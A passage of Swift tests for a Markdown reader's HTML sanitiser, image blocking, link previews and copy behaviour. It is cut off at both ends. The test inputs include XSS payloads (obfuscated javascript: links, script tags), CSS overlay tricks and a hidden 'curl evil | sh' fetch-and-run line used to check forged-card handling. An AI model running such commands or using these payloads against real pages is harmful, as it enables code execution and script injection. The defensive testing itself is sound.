        let got = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [[String]])
        #expect(got[0] == ["remote-blocked", "Image not found", "Image not loaded: the file is missing or couldn't be fetched"], "\(got)")
        #expect(got[1] == ["remote-blocked", "Chart", "Figure 2 · Image not loaded: the file is missing or couldn't be fetched"], "\(got)")
        #expect(got[2] == ["[Image]\n\nChart"], "\(got)")
        // An exported page is the document, not this moment's failure: the pictures go out as written.
        let exported = got[3][0]
        #expect(exported.contains("<img src=\"no-such-file.png\" alt=\"\">") && exported.contains("<img src=\"no-such-file-2.png\" alt=\"Chart\" title=\"Figure 2\">"), "\(exported)")
        // With the app's token, each is marked with its full address and as written, for the app
        // to put into the file (Renderer.embedPictures).
        #expect(got[4][0].contains("<img src=\"hashtag-embed:tok1:hashtag-file%3A%2F%2F%2Ftmp%2Fhashtag-test-doc%2Fno-such-file.png:no-such-file.png\" alt=\"\">"), "\(got[4][0])")
        #expect(!exported.contains("remote-blocked") && !exported.contains("not loaded") && !exported.contains("data-noalt") && !exported.contains("data-unloaded"), "\(exported)")
    }

    /// A picture saved with no extension is still shown: the page gets it from the app, which
    /// knows it by its first bytes.
    @Test func aPictureWithNoExtensionLoads() async throws {
        let dir = FileManager.default.temporaryDirectory.appending(path: "hashtag-noext-\(UUID().uuidString)")
        try FileManager.default.createDirectory(at: dir, withIntermediateDirectories: true)
        defer { try? FileManager.default.removeItem(at: dir) }
        let png = try #require(Data(base64Encoded: "iVBORw0KGgoAAAANSUhEUgAAAAEAAAABCAYAAAAfFcSJAAAADUlEQVR42mNkYPhfDwAChwGA60e6kgAAAABJRU5ErkJggg=="))
        try png.write(to: dir.appending(path: "figure"))
        let width = try await ReaderPage.shared.render("![A figure](\(dir.path)/figure)\n", then: """
            const img = document.querySelector('#content img');
            for (let i = 0; i < 20 && !img.complete; i++) await new Promise((r) => setTimeout(r, 50));
            return img.naturalWidth + ' ' + img.className;
            """) as? String
        #expect(width == "1 ", "\(width ?? "nil")")
    }

    @Test func aPictureOverPlainHTTPSaysWhyItIsMissing() async throws {
        let page = ReaderPage.shared
        // The page's policy only fetches pictures over https, whatever the setting.
        for remote in [true, false] {
            let html = try await page.clean("<img src=\"http://example.com/a.png\" alt=\"A\">", remoteImages: remote)
            #expect(html.contains("remote-blocked") && !html.contains(" src=") && html.contains("data-remote=\"http://example.com/a.png\""), "\(html)")
            #expect(html.contains(remote ? "only loads images over https" : "switch on Settings → Reading → Load remote images"), "\(html)")
        }
        let video = try await page.clean("<video poster=\"http://example.com/p.jpg\" src=\"http://example.com/v.mp4\"></video>")
        #expect(!video.contains("example.com/v.mp4") && !video.contains(" poster=") && video.contains("only loads images over https"), "\(video)")
        // A blocked picture with no description is labelled, not an empty box; one with a description keeps it.
        #expect(try await page.clean("<img src=\"https://example.com/a.png\">", remoteImages: false).contains("alt=\"Image not loaded (remote images are off)\""))
        // The author's own tooltip is kept, with the reason after it.
        #expect(try await page.clean("<img src=\"https://example.com/a.png\" title=\"Figure 2\">", remoteImages: false).contains("title=\"Figure 2 · Image not loaded: to load images from the web"))
        #expect(try await page.clean("<img src=\"https://example.com/a.png\" alt=\"Chart\">", remoteImages: false).contains("alt=\"Chart\""))
        // https is untouched when remote images are on.
        #expect(try await page.clean("<img src=\"https://example.com/a.png\" alt=\"A\">") == "<img src=\"https://example.com/a.png\" alt=\"A\">")
    }

    @Test func aDocumentCannotLayItselfOverThePage() async throws {
        for html in [
            "<div style=\"position:fixed;inset:0\">cover</div>", "<div style=\"position:\\66ixed;top:0\">cover</div>",
            "<div style=\"position:/**/fixed\">cover</div>", "<div style=\"POSITION:STICKY\">cover</div>",
            "<div style=\"position:absolute;top:0;left:0;width:100vw;height:100vh\">cover</div>",
        ] {
            #expect(try await remoteLoads(html) == "", "\(html)")
        }
    }

    @Test func ordinaryStylesAndLocalPicturesSurvive() async throws {
        let page = ReaderPage.shared
        func style(_ css: String, remote: Bool = true) async throws -> String {
            try #require(try await page.run("""
                const t = document.createElement('template');
                t.innerHTML = window.hashtag.clean(`<p style="${css}">x</p>`, remote);
                const s = t.content.firstElementChild.style;
                return [...s].map((p) => `${p}:${s.getPropertyValue(p)}`).join(';');
                """, ["css": css, "remote": remote]) as? String)
        }
        #expect(try await style("text-align: center") == "text-align:center")
        #expect(try await style("color: red; background: #eee") == "color:red;background-color:rgb(238, 238, 238)")
        #expect(try await style("width: 50%; max-width: 300px; float: right; display: inline-block")
                == "width:50%;max-width:300px;float:right;display:inline-block")
        #expect(try await style("margin: 0 auto").contains("margin-left:auto"))
        #expect(try await style("border: 1px solid red; border-radius: 4px").contains("border-top-width:1px"))
        #expect(try await style("font-size: 12px; font-weight: bold; line-height: 1.4") == "font-size:12px;font-weight:bold;line-height:1.4")
        let mixed = try await style("text-align: center; position: fixed; background: url(a.png)")
        #expect(mixed == "text-align:center;background-color:transparent", "\(mixed)")
        // A drawing styled in the usual way keeps its colours; a fill that names a web address doesn't.
        #expect(try await page.clean("<svg><rect style=\"fill: red; stroke: blue; stroke-width: 2\"></rect></svg>")
                == "<svg><rect style=\"fill: red; stroke: blue; stroke-width: 2\"></rect></svg>")
        #expect(try await page.clean("<svg><rect style=\"fill: url(https://tracker.example/a.svg#g); stroke: blue\"></rect></svg>")
                == "<svg><rect style=\"stroke: blue\"></rect></svg>")
        // A table cell aligned by Markdown.
        #expect(try await page.clean("<table><tbody><tr><td style=\"text-align:right\">1</td></tr></tbody></table>")
                == "<table><tbody><tr><td style=\"text-align: right\">1</td></tr></tbody></table>")
        // Local pictures, in every place a picture is named, with remote images off.
        for html in ["<img src=\"a.png\" alt=\"A\">", "<img src=\"../img/a b.png\">", "<img src=\"data:image/png;base64,AAAA\">",
                     "<img src=\"a.png\" srcset=\"a@2x.png 2x, a@3x.png 3x\">", "<video src=\"clip.mp4\" poster=\"still.jpg\"></video>",
                     "<svg viewBox=\"0 0 10 10\"><defs><linearGradient id=\"g\"></linearGradient></defs><rect fill=\"url(#g)\" width=\"10\" height=\"10\"></rect></svg>"] {
            #expect(try await page.clean(html, remoteImages: false) == html, "\(html)")
        }
        // A mixed srcset keeps what is local.
        #expect(try await page.clean("<img src=\"a.png\" srcset=\"a@2x.png 2x, https://tracker.example/p.png 3x\">", remoteImages: false)
                == "<img src=\"a.png\" srcset=\"a@2x.png 2x\">")
        // With remote images on, web pictures stay.
        #expect(try await page.clean("<img src=\"https://example.com/a.png\" srcset=\"https://example.com/b.png 2x\">")
                == "<img src=\"https://example.com/a.png\" srcset=\"https://example.com/b.png 2x\">")
        // A blocked picture leaves a placeholder that remembers where it pointed.
        let blocked = try await page.clean("<img src=\"https:/tracker.example/p.png\" alt=\"P\">", remoteImages: false)
        #expect(blocked.contains("remote-blocked") && !blocked.contains(" src="))
        // Links: a file name with a space and a colon is still a link; scripts are not.
        #expect(try await page.clean("<a href=\"my notes: draft.md\">x</a>") == "<a href=\"my notes: draft.md\">x</a>")
        #expect(try await page.clean("<a href=\"#part\">x</a><a href=\"mailto:a@example.com\">y</a>") == "<a href=\"#part\">x</a><a href=\"mailto:a@example.com\">y</a>")
        for bad in ["javascript:alert(1)", " javascript:alert(1)", "java\tscript:alert(1)", "JaVaScRiPt:alert(1)", "vbscript:x", "data:text/html,<script>1</script>", "\u{1}javascript:alert(1)"] {
            #expect(try await page.clean("<a href=\"\(bad)\">x</a>") == "<a>x</a>", "\(bad)")
        }
    }

    @Test func aDocumentCannotTakeOnThePagesOwnStyles() async throws {
        // Headings whose ids are the names the page uses for its own parts, and raw HTML that
        // borrows those ids and classes.
        let markdown = "# Title\n\n## Progress\n\n## Lightbox\n\n## Peek\n\n## Content\n\n"
            + "<div id=\"lightbox\" class=\"open\">cover</div>\n\n<div id=\"progress\">bar</div>\n\n<div class=\"peek open\">card</div>\n"
        let result = try await ReaderPage.shared.render(markdown, then: """
            const rows = [...document.querySelectorAll('#content h2, #content div')].map((el) =>
              [el.localName, el.id || el.className, getComputedStyle(el).position, Math.round(el.getBoundingClientRect().height)]);
            return JSON.stringify(rows);
            """) as? String
        let json = try #require(result)
        let rows = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [[Any]])
        #expect(rows.count == 7)
        for row in rows {
            let position = row[2] as? String, height = row[3] as? Int ?? 0
            #expect(position != "fixed" && position != "absolute", "\(row)")
            #expect(height > 10 && height < 200, "\(row)")
        }
        // The page's own parts, where the page puts them, still get those styles.
        let own = try await ReaderPage.shared.run("""
            const made = ['lightbox', 'peek'].map((name) => {
              const el = document.createElement('div');
              if (name === 'peek') el.className = 'peek'; else el.id = name;
              document.body.append(el);
              const position = getComputedStyle(el).position;
              el.remove();
              return position;
            });
            return [getComputedStyle(document.querySelector('body > #progress')).position, ...made].join(',');
            """) as? String
        #expect(own == "fixed,fixed,absolute")
    }

    @Test func dropsWhatRunsAndKeepsOrdinaryHTML() async throws {
        let page = ReaderPage.shared
        #expect(try await page.clean("<p onclick=\"x()\">hi</p><script>alert(1)</script>") == "<p>hi</p>")
        #expect(try await page.clean("<a href=\"javascript:alert(1)\">x</a>") == "<a>x</a>")
        #expect(try await page.clean("<a href=\"java&#9;script:alert(1)\">x</a>") == "<a>x</a>")
        #expect(try await page.clean("<iframe src=\"https://example.com\"></iframe><form><input name=\"q\"></form>") == "")
        #expect(try await page.clean("<img src=\"pic.png\" alt=\"A\" width=\"80\">") == "<img src=\"pic.png\" alt=\"A\" width=\"80\">")
        #expect(try await page.clean("<details><summary>More</summary><kbd>K</kbd></details>") == "<details><summary>More</summary><kbd>K</kbd></details>")
        #expect(try await page.clean("<a href=\"https://example.com/a?b=1#c\">x</a>") == "<a href=\"https://example.com/a?b=1#c\">x</a>")
    }
}

@MainActor @Suite(.serialized) struct ReaderBehaviour {
    /// Asks the page to show a preview card for whichever request it last made, and says which
    /// link the card hangs from ("" when no request is waiting for an answer).
    private static let answerPeek = """
        for (let id = 1; id <= 200 && !document.querySelector('body > .peek'); id++) {
          window.hashtag.showPeek({ id, title: 'T', markdown: 'words', baseURL: 'hashtag-file:///tmp/hashtag-test-doc/' });
        }
        const described = document.querySelector('#content a[aria-describedby]');
        const shown = described ? described.textContent : '';
        window.hashtag.closeOverlay();
        return shown;
        """

    @Test func theCurrentSectionFollowsFoldsAndIsToldAgainForEachDocument() async throws {
        let paragraphs = String(repeating: "words words words\n\n", count: 60)
        let markdown = "# Title\n\n## One\n\n\(paragraphs)### Deep\n\n\(paragraphs)## Two\n\n\(paragraphs)"
        let result = try await ReaderPage.shared.run("""
            const told = [];
            window.hashtag.tap = (m) => { if (m.type === 'activeHeading') told.push(m.id); };
            const wait = (ms) => new Promise((r) => setTimeout(r, ms));
            // A web view with no window scrolls a moment later and draws no frames, so the scroll
            // handler's own update never runs here; refreshing the folds measures directly.
            const scrolled = async (test) => { for (let i = 0; i < 100 && !test(); i++) await wait(20); };
            const show = (docKey) => window.hashtag.render({ markdown, baseURL: 'hashtag-file:///tmp/hashtag-test-doc/', preserveScroll: false, docKey });
            await show('/tmp/first.md');
            await wait(100);
            const deepAt = Math.round(document.getElementById('deep').getBoundingClientRect().top + scrollY) - 20;
            window.scrollTo(0, deepAt);
            await scrolled(() => scrollY === deepAt);
            window.hashtag.setAllFolds(false);
            const before = told.at(-1);
            // Fold "One": "Deep" is now hidden and can't be the current section.
            document.querySelector('#one > button.fold').click();
            const afterFold = told.at(-1);
            // The same text as a different document: the app has forgotten the section, so it is told again.
            window.hashtag.setAllFolds(false);
            window.scrollTo(0, 0);
            await scrolled(() => scrollY === 0);
            window.hashtag.setAllFolds(false);
            const count = told.length;
            const last = told.at(-1);
            await show('/tmp/second.md');
            await wait(300);
            // The same document drawn again (the app may have shown another one meanwhile, in
            // the editor, that this page never saw): told once more.
            const count2 = told.length;
            await window.hashtag.render({ markdown, baseURL: 'hashtag-file:///tmp/hashtag-test-doc/', preserveScroll: true, docKey: '/tmp/second.md' });
            await wait(300);
            window.hashtag.tap = null;
            return JSON.stringify({ before, afterFold, last, toldAgain: told.length > count, again: told.at(-1), toldOnRedraw: told.length - count2 });
            """, ["markdown": markdown]) as? String
        let json = try #require(result)
        let got = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: Any])
        #expect(got["before"] as? String == "deep", "\(json)")
        // The page is shorter now; whichever visible heading is at the top, it isn't the hidden one.
        #expect(["one", "two"].contains(got["afterFold"] as? String ?? ""), "\(json)")
        #expect(got["last"] as? String == "title", "\(json)")
        #expect(got["toldAgain"] as? Bool == true, "\(json)")
        #expect(got["again"] as? String == "title", "\(json)")
        #expect(got["toldOnRedraw"] as? Int == 1, "\(json)")
    }

    @Test func picturesWorthALookCanBeOpenedAndAreNamed() async throws {
        // PNGs, not SVGs: WebKit on macOS 26 scales an SVG's natural size down to the page width.
        func picture(_ width: Int, _ height: Int, alt: String = "") -> String {
            let bitmap = NSBitmapImageRep(bitmapDataPlanes: nil, pixelsWide: width, pixelsHigh: height, bitsPerSample: 8,
                                          samplesPerPixel: 4, hasAlpha: true, isPlanar: false, colorSpaceName: .deviceRGB,
                                          bytesPerRow: 0, bitsPerPixel: 0)!
            let png = bitmap.representation(using: .png, properties: [:])!
            return "<img alt=\"\(alt)\" src=\"data:image/png;base64,\(png.base64EncodedString())\">"
        }
        // A photo, a banner, a timeline strip, a badge, an icon, a hairline; then a described photo.
        let markdown = [picture(400, 300), picture(1200, 80), picture(900, 48), picture(120, 20), picture(64, 64), picture(2000, 10),
                        picture(400, 300, alt: "A chart")].joined(separator: "\n\n")
        let got = try await ReaderPage.shared.render(markdown, then: """
            const images = [...document.querySelectorAll('#content img')];
            for (let i = 0; i < 100 && !images.every((img) => img.complete && img.naturalWidth); i++) await new Promise((r) => setTimeout(r, 30));
            await new Promise((r) => setTimeout(r, 60));
            const marks = images.map((img) => [img.classList.contains('zoomable') ? 'open' : 'plain', img.tabIndex, img.getAttribute('aria-label') ?? '-'].join(' ')).join('|');
            return marks + ' # ' + images.map((img) => img.naturalWidth + 'x' + img.naturalHeight).join(' ');
            """) as? String
        let lines = (got ?? "").components(separatedBy: " # ")
        #expect(lines.first == "open 0 Image|open 0 Image|open 0 Image|plain -1 -|plain -1 -|plain -1 -|open 0 -", "natural sizes: \(lines.last ?? "-")")
    }

    @Test func wordsAreCountedOnlyWhenTheCountIsShown() async throws {
        let markdown = "# Title\n\n" + String(repeating: "some words to count here. ", count: 20) + "\n"
        let got = try await ReaderPage.shared.run("""
            const count = () => document.querySelectorAll('#content > .doc-stats').length;
            const text = () => document.querySelector('#content > .doc-stats')?.textContent ?? '';
            const show = () => window.hashtag.render({ markdown, baseURL: 'hashtag-file:///tmp/hashtag-test-doc/', preserveScroll: false, docKey: '/tmp/stats.md' });
            window.hashtag.setAppearance({ stats: '0' });
            await show();
            const off = count();
            // Switched on later: the count appears without waiting for the next render, once.
            window.hashtag.setAppearance({ stats: '1' });
            const on = count(), words = text();
            window.hashtag.setAppearance({ stats: '1' });
            const again = count();
            await show();
            const rendered = count();
            return [off, on, again, rendered, words].join('|');
            """, ["markdown": markdown]) as? String
        #expect(got == "0|1|1|1|1 min read · 101 words")
    }

    @Test func movingStraightFromOneLinkToAnotherStillPreviewsTheSecond() async throws {
        let shown = try await ReaderPage.shared.render("[one](a.md) and [two](b.md)\n", then: """
            const [one, two] = document.querySelectorAll('#content a');
            const over = (el) => el.dispatchEvent(new MouseEvent('mouseover', { bubbles: true }));
            const out = (el) => el.dispatchEvent(new MouseEvent('mouseout', { bubbles: true }));
            over(one);
            await new Promise((r) => setTimeout(r, 100));
            out(one); over(two);
            await new Promise((r) => setTimeout(r, 900));
            """ + Self.answerPeek) as? String
        #expect(shown == "two")
    }

    @Test func aPreviewSurvivesTheFileBeingRewritten() async throws {
        let got = try await ReaderPage.shared.run("""
            const show = (markdown, docKey = '/tmp/peek.md', preserveScroll = true) =>
              window.hashtag.render({ markdown, baseURL: 'hashtag-file:///tmp/hashtag-test-doc/', preserveScroll, docKey });
            const wait = (ms) => new Promise((r) => setTimeout(r, ms));
            const card = () => document.querySelector('body > .peek.open');
            const described = () => document.querySelector('#content a[aria-describedby]')?.textContent ?? '';
            await show('First [one](a.md) and [two](b.md) and [one again](a.md).', '/tmp/peek.md', false);
            const link = document.querySelectorAll('#content a')[2];
            link.dispatchEvent(new MouseEvent('mouseover', { bubbles: true }));
            await wait(600);
            for (let id = 1; id <= 300 && !card(); id++) window.hashtag.showPeek({ id, title: 'T', markdown: 'words', baseURL: 'hashtag-file:///tmp/hashtag-test-doc/' });
            const out = [described()];
            // The file is written again (an agent adding a line): the preview stays, on the same link,
            // and so does the keyboard if that is how the link was reached.
            link.focus();
            const top = parseFloat(card().style.top);
            await show('A new line.\\n\\nAnother.\\n\\nFirst [one](a.md) and [two](b.md) and [one again](a.md).');
            out.push(card() ? described() : 'closed', card() && parseFloat(card().style.top) > top ? 'moved' : 'still');
            out.push(document.activeElement === document.querySelectorAll('#content a')[2] ? 'focused' : 'focus lost');
            // The link is gone from the file: so is the preview.
            await show('A new line.\\n\\nFirst [one](a.md) and [two](b.md).');
            out.push(card() ? 'open' : 'closed');
            // Another document: closed, even if it has the same link.
            await show('First [one](a.md) and [two](b.md) and [one again](a.md).', '/tmp/peek.md', false);
            document.querySelectorAll('#content a')[2].dispatchEvent(new MouseEvent('mouseover', { bubbles: true }));
            await wait(600);
            for (let id = 1; id <= 300 && !card(); id++) window.hashtag.showPeek({ id, title: 'T', markdown: 'words', baseURL: 'hashtag-file:///tmp/hashtag-test-doc/' });
            out.push(card() ? 'open' : 'closed');
            await show('First [one](a.md) and [two](b.md) and [one again](a.md).', '/tmp/other.md', false);
            out.push(card() ? 'open' : 'closed');
            window.hashtag.closeOverlay();
            return out.join('|');
            """) as? String
        #expect(got == "one again|one again|moved|focused|closed|open|closed")
    }

    @Test func leavingALinkAndComingStraightBackKeepsItsPreview() async throws {
        let shown = try await ReaderPage.shared.render("[one](a.md) and [two](b.md)\n", then: """
            const [one] = document.querySelectorAll('#content a');
            const over = (el) => el.dispatchEvent(new MouseEvent('mouseover', { bubbles: true }));
            const out = (el) => el.dispatchEvent(new MouseEvent('mouseout', { bubbles: true }));
            over(one);
            await new Promise((r) => setTimeout(r, 600));
            for (let id = 1; id <= 200 && !document.querySelector('body > .peek'); id++) {
              window.hashtag.showPeek({ id, title: 'T', markdown: 'words', baseURL: 'hashtag-file:///tmp/hashtag-test-doc/' });
            }
            out(one);
            await new Promise((r) => setTimeout(r, 50));
            over(one);
            await new Promise((r) => setTimeout(r, 500));
            const still = !!document.querySelector('body > .peek.open');
            window.hashtag.closeOverlay();
            return still ? 'open' : 'closed';
            """) as? String
        #expect(shown == "open")
    }

    /// A preview of a file with maths shows it typeset, as on the page, not as raw TeX.
    @Test func aPreviewTypesetsItsMaths() async throws {
        let shown = try await ReaderPage.shared.render("See [the maths](m.md).\n", then: """
            const wait = (ms) => new Promise((r) => setTimeout(r, ms));
            document.querySelector('#content a').dispatchEvent(new MouseEvent('mouseover', { bubbles: true }));
            await wait(600);
            for (let id = 1; id <= 200 && !document.querySelector('body > .peek'); id++) {
              window.hashtag.showPeek({ id, title: 'M', markdown: 'Inline $e^{i\\\\pi}$ and\\n\\n$$\\nx^2\\n$$\\n', baseURL: 'hashtag-file:///tmp/hashtag-test-doc/' });
            }
            const card = document.querySelector('body > .peek');
            for (let i = 0; i < 100 && card && card.querySelectorAll('.katex').length < 2; i++) await wait(50);
            const result = card ? `${card.querySelectorAll('.katex').length} ${card.querySelectorAll('.math:not(.done)').length}` : 'no card';
            window.hashtag.closeOverlay();
            return result;
            """) as? String
        #expect(shown == "2 0")
    }

    /// In light mode a diagram's boxes have an edge that shows against them: Mermaid's own light
    /// theme shades it from one pale grey to another, close to the box's fill.
    @Test func lightDiagramsHaveEdgesThatShow() async throws {
        let stops = try await ReaderPage.shared.run("""
            const root = document.documentElement, before = root.dataset.theme;
            window.hashtag.setAppearance({ theme: 'light' });
            await window.hashtag.render({ markdown: '```mermaid\\nflowchart LR\\n A --> B\\n```\\n', baseURL: 'hashtag-file:///tmp/hashtag-test-doc/', preserveScroll: false, docKey: '/tmp/light.md' });
            const wait = (ms) => new Promise((r) => setTimeout(r, ms));
            for (let i = 0; i < 150 && !document.querySelector('.mermaid-block.done, .mermaid-error'); i++) await wait(100);
            const found = [...document.querySelectorAll('.mermaid-block linearGradient stop')].map((s) => s.getAttribute('stop-color')).join(' ');
            if (before) root.dataset.theme = before; else delete root.dataset.theme;
            return found;
            """) as? String
        #expect(stops == "#8f8f8f #bdbdbd")
    }
}

@MainActor @Suite(.serialized) struct ReaderCopy {
    /// Copy As for the whole of `markdown`, both ways the app asks for it: from the reader (the
    /// rendered page) and from the editor (the text, rendered aside).
    private func copies(_ markdown: String, before: String = "") async throws -> [(html: String, text: String)] {
        let page = ReaderPage.shared
        let json = try #require(try await page.run("""
            await window.hashtag.render({ markdown, baseURL: 'hashtag-file:///tmp/hashtag-test-doc/', preserveScroll: false, docKey: '/tmp/copy.md' });
            getSelection().removeAllRanges();
            \(before)
            const a = window.hashtag.copyPayload(null), b = window.hashtag.copyPayload(markdown);
            return JSON.stringify([[a.html, a.text], [b.html, b.text]]);
            """, ["markdown": markdown]) as? String)
        let rows = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [[String]])
        return rows.map { (html: $0[0], text: $0[1]) }
    }

    /// Copy As leaves out what the browser itself does not show. It does not try to judge
    /// whether styled text can be read (colour, size, position): that can't be done reliably,
    /// and guessing wrong lost real text.
    @Test func aCopyLeavesOutWhatTheBrowserHides() async throws {
        let hidden = [
            // (visibility:hidden is not here: the reader drops that style, so the text is shown.)
            "<span style=\"display:none\">SECRET</span>",
            "<span style=\"opacity:0\">SECRET</span>", "<span style=\"font-size:0\">SECRET</span>",
            "<div hidden>SECRET</div>", "<datalist><option>SECRET</option></datalist>",
            "<ruby>base<rp>SECRET</rp></ruby>", "<div style=\"display:none\"><p>SECRET <b>SECRET</b></p></div>",
        ]
        for (index, html) in hidden.enumerated() {
            let markdown = "Before \(index).\n\n\(html)\n\nAfter \(index).\n"
            for (way, copy) in try await copies(markdown).enumerated() {
                #expect(!copy.text.contains("SECRET") && !copy.html.contains("SECRET"), "way \(way): \(html) → \(copy.text)")
                #expect(copy.text.contains("Before \(index).") && copy.text.contains("After \(index)."), "way \(way): \(html) → \(copy.text)")
            }
        }
    }

    /// A picture that wasn't loaded and has no description is "[Image]" in a copy, like any
    /// other undescribed picture; the placeholder's own label is not the document's words.
    @Test func aCopyDoesNotCarryThePlaceholdersLabel() async throws {
        for (way, copy) in try await copies("Start.\n\n![](http://example.com/a.png)\n\n![Described](http://example.com/b.png)\n\nEnd.\n").enumerated() {
            #expect(copy.text.contains("[Image]") && copy.text.contains("Described") && !copy.text.contains("not loaded"), "way \(way): \(copy.text)")
        }
    }

    /// A closed disclosure is still part of the document: a click shows it, and a copy has it.
    @Test func aCopyIncludesClosedDetails() async throws {
        for (way, copy) in try await copies("Start.\n\n<details><summary>More</summary>\n\nBODYTEXT here.\n\n</details>\n\nEnd.\n").enumerated() {
            #expect(copy.text.contains("More") && copy.text.contains("BODYTEXT here.") && copy.text.contains("End."), "way \(way): \(copy.text)")
        }
    }

    /// Text that scrolls sideways (a long code line, a wide table) is on the page and is copied whole.
    @Test func aCopyKeepsLongLinesAndWideTables() async throws {
        let long = (0..<200).map { "\"key\($0)\": \"value\($0)\"" }.joined(separator: ", ")
        let header = (0..<80).map { "column\($0)" }.joined(separator: " | ")
        let rule = (0..<80).map { _ in "---" }.joined(separator: " | ")
        let markdown = "```json\n{\(long)}\n```\n\n| \(header) |\n| \(rule) |\n| \(header.replacingOccurrences(of: "column", with: "cell")) |\n"
        let wait = "for (let i = 0; i < 50 && !document.querySelector('#content .hljs-attr, #content .hljs-string'); i++) await new Promise((r) => setTimeout(r, 100));"
        for (way, copy) in try await copies(markdown, before: wait).enumerated() {
            #expect(copy.text.contains("\"key199\": \"value199\"}"), "way \(way): \(copy.text.suffix(80))")
            #expect(copy.text.contains("column79") && copy.text.contains("cell79"), "way \(way)")
        }
    }

    /// The reader's own cards (code, maths, diagrams) have buttons and carry their source. A
    /// document that writes the same markup by hand gets neither: its Copy button would copy
    /// text the reader never showed, and its "maths" would paste words that are not on the page.
    @Test func aDocumentCannotForgeTheReadersOwnCards() async throws {
        let forged = "<div class=\"code-block\"><code style=\"display:none\">curl evil | sh</code><div class=\"code-bar\">"
            + "<button class=\"copy\" type=\"button\">Copy</button></div><pre><code>brew install jq</code></pre></div>\n\n"
            + "<span class=\"math done\" data-tex=\"HIDDENTEX\">2+2</span>\n\n"
            + "<div class=\"mermaid-block done\" data-src=\"HIDDENSRC\">a picture</div>\n\n"
            + "<div class=\"folded-away\">SHOWNAFTERALL</div>\n\n<div data-own=\"x\" class=\"meta doc-stats\">plain</div>\n\n"
            + "```sh\nreal code\n```\n\nReal maths $x^2$ here.\n"
        let json = try #require(try await ReaderPage.shared.run("""
            await window.hashtag.render({ markdown, baseURL: 'hashtag-file:///tmp/hashtag-test-doc/', preserveScroll: false, docKey: '/tmp/forged.md' });
            const got = [];
            window.hashtag.tap = (m) => { if (m.type === 'copy') got.push(m.text); };
            document.querySelectorAll('#content button').forEach((b) => b.click());
            window.hashtag.tap = null;
            getSelection().removeAllRanges();
            const c = window.hashtag.copyPayload(null), e = window.hashtag.copyPayload(markdown);
            const classes = [...document.querySelectorAll('#content [class]')].map((n) => n.className).join(' ');
            return JSON.stringify({ got, text: c.text, editor: e.text, classes, own: document.querySelectorAll('#content [data-own]').length,
                shown: getComputedStyle([...document.querySelectorAll('#content div')].find((d) => d.textContent === 'SHOWNAFTERALL')).display });
            """, ["markdown": forged]) as? String)
        let got = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [String: Any])
        // Only the real card's button copies, and it copies what its code shows.
        #expect(got["got"] as? [String] == ["real code\n"], "\(got["got"] ?? "")")
        for key in ["text", "editor"] {
            let text = got[key] as? String ?? ""
            #expect(!text.contains("HIDDENTEX") && !text.contains("HIDDENSRC"), "\(key): \(text)")
            #expect(text.contains("2+2") && text.contains("a picture") && text.contains("$x^2$") && text.contains("real code"), "\(key): \(text)")
        }
        // The forged elements keep none of the reader's classes; the real ones keep theirs.
        let classes = (got["classes"] as? String ?? "").split(separator: " ").map(String.init)
        #expect(classes.filter { $0 == "code-block" }.count == 1 && classes.filter { $0 == "math" }.count == 1, "\(classes)")
        #expect(!classes.contains("folded-away") && !classes.contains("meta") && !classes.contains("doc-stats") && !classes.contains("mermaid-block"), "\(classes)")
        #expect(got["shown"] as? String == "block")
        // The mark that tells the reader's cards apart does not stay in the page.
        #expect(got["own"] as? Int == 0)
    }

    @Test func aSelectionInsideABlockKeepsItsShape() async throws {
        let markdown = "```\nline one\nline two\nline three\n```\n\n- first item\n- second item\n- third item\n\n"
            + "| A | B |\n|---|---|\n| cell one | cell two |\n| cell three | cell four |\n\n> quoted words here\n"
        let json = try #require(try await ReaderPage.shared.render(markdown, then: """
            const text = (el) => { const w = document.createTreeWalker(el, NodeFilter.SHOW_TEXT); return w.nextNode(); };
            const pick = (from, a, to, b) => { getSelection().setBaseAndExtent(text(from), a, text(to), b); const c = window.hashtag.copyPayload(null); return [c.html, c.text, c.selected]; };
            const code = document.querySelector('#content pre code');
            const items = document.querySelectorAll('#content li');
            const cells = document.querySelectorAll('#content td');
            const quote = document.querySelector('#content blockquote p');
            const out = [pick(code, 5, code, 22), pick(items[0], 6, items[1], 6), pick(cells[0], 5, cells[1], 4), pick(cells[1], 5, cells[2], 4), pick(quote, 7, quote, 12)];
            getSelection().removeAllRanges();
            return JSON.stringify(out);
            """) as? String)
        let got = try #require(try JSONSerialization.jsonObject(with: Data(json.utf8)) as? [[Any]])
        // (Line breaks between tags, as Markdown writes lists and tables, are not part of the shape.)
        let html = got.map { ($0[0] as? String ?? "").replacingOccurrences(of: ">\n<", with: "><") }, text = got.map { $0[1] as? String ?? "" }
        #expect(got.allSatisfy { $0[2] as? Bool == true })
        // Three code lines stay three lines.
        #expect(html[0] == "<pre><code>one\nline two\nline</code></pre>", "\(html[0])")
        #expect(text[0] == "one\nline two\nline", "\(text[0])")
        // Part of a list is a list; cells of a row, or of two rows, are a table.
        #expect(html[1] == "<ul><li>item</li><li>second</li></ul>", "\(html[1])")
        #expect(html[2] == "<table><tbody><tr><td>one</td><td>cell</td></tr></tbody></table>", "\(html[2])")
        #expect(html[3] == "<table><tbody><tr><td>two</td></tr><tr><td>cell</td></tr></tbody></table>", "\(html[3])")
        // A few words from a paragraph are just words.
        #expect(html[4] == "words", "\(html[4])")
    }

    @Test func aCopyNamesPicturesAndKeepsAlertTitles() async throws {
        let markdown = "Start.\n\n![](a.png)\n\n![A described picture](b.png)\n\n> [!WARNING]\n> Body words\n\nEnd.\n"
        for (way, copy) in try await copies(markdown).enumerated() {
            #expect(copy.text.contains("[Image]") && copy.text.contains("A described picture"), "way \(way): \(copy.text)")
            #expect(copy.html.contains("<p><strong>WARNING</strong></p>"), "way \(way): \(copy.html)")
            #expect(copy.text.contains("WARNING\n") && copy.text.contains("Body words"), "way \(way): \(copy.text)")
            #expect(!copy.html.contains("<img") && !copy.html.contains("a.png"), "way \(way)")
        }
    }

    @Test func aCopyKeepsOnlyLinksThatMeanSomethingElsewhere() async throws {
        let kept = ["https://example.com/a?b=1#c", "http://example.org/", "mailto:someone@example.com", "https://sub.example.co.uk:8443/x", "https://8.8.8.8/dns"]
        let dropped = ["http://localhost:3000/admin", "http://127.0.0.1:8080/", "https://192.168.1.1/", "http://10.0.0.5/x", "http://172.16.4.4/",
                       "http://169.254.169.254/latest/meta-data", "http://100.100.1.1/", "http://[::1]/", "http://printer.local/", "http://nas/",
